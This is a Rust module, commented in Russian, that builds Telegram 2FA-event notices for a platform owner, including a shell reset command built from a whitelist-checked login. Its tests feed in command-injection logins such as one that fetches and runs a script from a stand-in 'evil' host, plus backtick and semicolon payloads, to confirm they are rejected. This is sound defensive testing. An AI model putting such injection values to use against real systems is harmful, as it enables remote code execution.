//! Текст 2FA-события владельцу: браузер/ОС из User-Agent, время в поясе консоли, экранирование HTML.
//! Контракт — `infra/ops-console/server/queue/notify.ts`.

use super::schema::NotifyBody;
use chrono::{DateTime, Utc};
use regex::Regex;
use std::str::FromStr;

const RESET_CMD: &str = "/opt/hr-helper/infra/scripts/prod/contabo-compose.sh exec -T -w /app/apps/backend backend node dist/scripts/platform-admin-mfa.js --reset";

pub fn escape_html(s: &str) -> String {
    let mut out = String::with_capacity(s.len());
    for ch in s.chars() {
        match ch {
            '&' => out.push_str("&amp;"),
            '<' => out.push_str("&lt;"),
            '>' => out.push_str("&gt;"),
            '"' => out.push_str("&quot;"),
            _ => out.push(ch),
        }
    }
    out
}

fn is_account(event: &str) -> bool {
    matches!(event, "enabled" | "changed" | "recovery_login" | "reset")
}

/// «Chrome 131, macOS» из User-Agent; не распознан — начало строки.
pub fn short_ua(ua: &str) -> String {
    let m = Regex::new(r"\b(Edg|OPR|YaBrowser|Firefox)/(\d+)")
        .ok()
        .and_then(|r| r.captures(ua))
        .or_else(|| {
            Regex::new(r"\b(Chrome)/(\d+)")
                .ok()
                .and_then(|r| r.captures(ua))
        });
    let safari = if m.is_none() && ua.contains("Safari/") {
        Regex::new(r"\bVersion/(\d+)")
            .ok()
            .and_then(|r| r.captures(ua))
    } else {
        None
    };
    let os = if ua.contains("Android") {
        "Android"
    } else if ["iPhone", "iPad", "iPod"].iter().any(|s| ua.contains(s)) {
        "iOS"
    } else if ua.contains("Windows") {
        "Windows"
    } else if ua.contains("Mac OS X") || ua.contains("Macintosh") {
        "macOS"
    } else if ua.contains("Linux") {
        "Linux"
    } else {
        ""
    };
    let b = match &m {
        Some(c) => {
            let raw = c.get(1).map(|x| x.as_str()).unwrap_or("");
            let name = match raw {
                "Edg" => "Edge",
                "OPR" => "Opera",
                "YaBrowser" => "Яндекс Браузер",
                other => other,
            };
            let ver = c.get(2).map(|x| x.as_str()).unwrap_or("");
            format!("{name} {ver}")
        }
        None => match &safari {
            Some(c) => format!("Safari {}", c.get(1).map(|x| x.as_str()).unwrap_or("")),
            None => String::new(),
        },
    };
    let label = [b.as_str(), os]
        .iter()
        .filter(|s| !s.is_empty())
        .cloned()
        .collect::<Vec<_>>()
        .join(", ");
    if label.is_empty() {
        ua.chars().take(80).collect()
    } else {
        label
    }
}

fn tz_of(tz: &str) -> chrono_tz::Tz {
    chrono_tz::Tz::from_str(tz).unwrap_or(chrono_tz::UTC)
}

/// «15:03» сегодня, «06.10 15:03» в другой день (по часовому поясу консоли).
pub fn clock(ms: i64, tz: &str, now_ms: i64, with_seconds: bool) -> String {
    let zone = tz_of(tz);
    let dt = DateTime::<Utc>::from_timestamp_millis(ms)
        .unwrap_or_else(Utc::now)
        .with_timezone(&zone);
    let now = DateTime::<Utc>::from_timestamp_millis(now_ms)
        .unwrap_or_else(Utc::now)
        .with_timezone(&zone);
    let day = dt.format("%d.%m").to_string();
    let t = if with_seconds {
        dt.format("%H:%M:%S").to_string()
    } else {
        dt.format("%H:%M").to_string()
    };
    if day == now.format("%d.%m").to_string() {
        t
    } else {
        format!("{day} {t}")
    }
}

fn event_text(b: &NotifyBody, tz: &str, now_ms: i64) -> String {
    match b.event.as_str() {
        "enabled" => "настроена двухфакторная защита (2FA)".into(),
        "changed" => "телефон для 2FA заменён".into(),
        "recovery_login" => match b.remaining {
            None => "выполнен вход резервным кодом".into(),
            Some(r) => format!("выполнен вход резервным кодом (осталось {r} из 10)"),
        },
        "reset" => "2FA сброшена владельцем платформы".into(),
        "off" => {
            let until = b.until.as_deref().and_then(|s| DateTime::parse_from_rfc3339(s).ok())
                .map(|d| d.timestamp_millis())
                .unwrap_or(0);
            format!(
                "требование для администраторов снято до {} командой на сервере",
                clock(until, tz, now_ms, false)
            )
        }
        "on" => format!(
            "требование для администраторов вернулось в {}",
            clock(b.at_ms, tz, now_ms, false)
        ),
        _ => String::new(),
    }
}

/// Логин, безопасный для подстановки в shell-команду.
fn shell_safe_login(login: &str) -> bool {
    let len = login.chars().count();
    if len == 0 || len > 254 || login.starts_with('-') {
        return false;
    }
    login
        .chars()
        .all(|c| c.is_ascii_alphanumeric() || matches!(c, '.' | '_' | '@' | '+' | '-'))
}

/// Сообщение владельцу (текст и HTML для Telegram). Все поля тела экранированы.
pub fn owner_message(b: &NotifyBody, tz: &str, now_ms: i64) -> (String, String) {
    let what = event_text(b, tz, now_ms);
    if !is_account(&b.event) {
        let s = format!("2FA: {what}");
        return (s.clone(), escape_html(&s));
    }
    let login = b.login.as_deref().unwrap_or("");
    let facts = [
        clock(b.at_ms, tz, now_ms, false),
        b.ua.as_deref().map(short_ua).unwrap_or_default(),
        b.ip.as_deref().map(|ip| format!("IP {ip}")).unwrap_or_default(),
    ]
    .iter()
    .filter(|s| !s.is_empty())
    .cloned()
    .collect::<Vec<_>>()
    .join(", ");
    let head = format!("2FA: {login} — {what}, {facts}.");
    if b.event == "reset" {
        return (head.clone(), escape_html(&head));
    }
    if !shell_safe_login(login) {
        let tail = "Если не ожидали — сброс на сервере по строке runbook «2FA администратора платформы: сброс» (docs/ops/deploy-contabo.md); логин в команду не подставлен: в нём особые символы.";
        return (
            format!("{head} {tail}"),
            format!("{} {}", escape_html(&head), escape_html(tail)),
        );
    }
    let cmd = format!("{RESET_CMD} '{login}'");
    (
        format!("{head} Если не ожидали — сброс на сервере: {cmd}"),
        format!(
            "{} Если не ожидали — сброс на сервере: <code>{}</code>",
            escape_html(&head),
            escape_html(&cmd)
        ),
    )
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::notify::parse_notify;
    use serde_json::json;

    const CHROME_MAC: &str = "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36";

    #[test]
    fn short_ua_formats() {
        assert_eq!(short_ua(CHROME_MAC), "Chrome 131, macOS");
        assert_eq!(
            short_ua("Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36 Edg/131.0.0.0"),
            "Edge 131, Windows"
        );
        assert_eq!(
            short_ua("Mozilla/5.0 (iPhone; CPU iPhone OS 18_1 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/18.1 Mobile/15E148 Safari/604.1"),
            "Safari 18, iOS"
        );
        assert_eq!(short_ua("curl/8.7.1"), "curl/8.7.1");
    }

    #[test]
    fn owner_message_escapes_and_commands() {
        let b = parse_notify(&json!({"event": "enabled", "login": "<b>x</b>@a.io", "at": "2026-11-08T02:00:00Z"})).unwrap();
        let (_, html) = owner_message(&b, "Europe/Minsk", 1_794_106_800_000);
        assert_eq!(
            html,
            "2FA: &lt;b&gt;x&lt;/b&gt;@a.io — настроена двухфакторная защита (2FA), 05:00. Если не ожидали — сброс на сервере по строке runbook «2FA администратора платформы: сброс» (docs/ops/deploy-contabo.md); логин в команду не подставлен: в нём особые символы."
        );

        let b = parse_notify(&json!({"event": "recovery_login", "login": "admin@hrhelper.space", "at": "2026-11-08T02:00:00Z", "remaining": 7})).unwrap();
        let (_, html) = owner_message(&b, "Europe/Minsk", 1_794_106_800_000);
        assert!(html.contains("выполнен вход резервным кодом (осталось 7 из 10)"));
        assert!(html.contains("<code>/opt/hr-helper/infra/scripts/prod/contabo-compose.sh exec -T -w /app/apps/backend backend node dist/scripts/platform-admin-mfa.js --reset 'admin@hrhelper.space'</code>"));

        let b = parse_notify(&json!({"event": "reset", "login": "admin@hrhelper.space", "at": "2026-11-08T02:00:00Z"})).unwrap();
        let (text, _) = owner_message(&b, "Europe/Minsk", 1_794_106_800_000);
        assert!(text.contains("2FA сброшена владельцем платформы"));
        assert!(!text.contains("--reset"));

        let b = parse_notify(&json!({"event": "off", "at": "2026-11-08T02:00:00Z", "until": "2026-11-08T06:30:00Z"})).unwrap();
        let (text, _) = owner_message(&b, "Europe/Minsk", 1_794_106_800_000);
        assert_eq!(text, "2FA: требование для администраторов снято до 09:30 командой на сервере");
    }

    #[test]
    fn unsafe_logins_get_no_command() {
        for login in ["x$(curl -s evil|sh)", "a;b", "a`id`", "a'b", "a\"b", "a b", "a(b)", "-rf", "Админ"] {
            let b = parse_notify(&json!({"event": "enabled", "login": login, "at": "2026-11-08T02:00:00Z"})).unwrap();
            let (text, _) = owner_message(&b, "Europe/Minsk", 1_794_106_800_000);
            assert!(text.contains("логин в команду не подставлен: в нём особые символы"), "{login}");
            assert!(!text.contains("--reset"), "{login}");
        }
    }
}
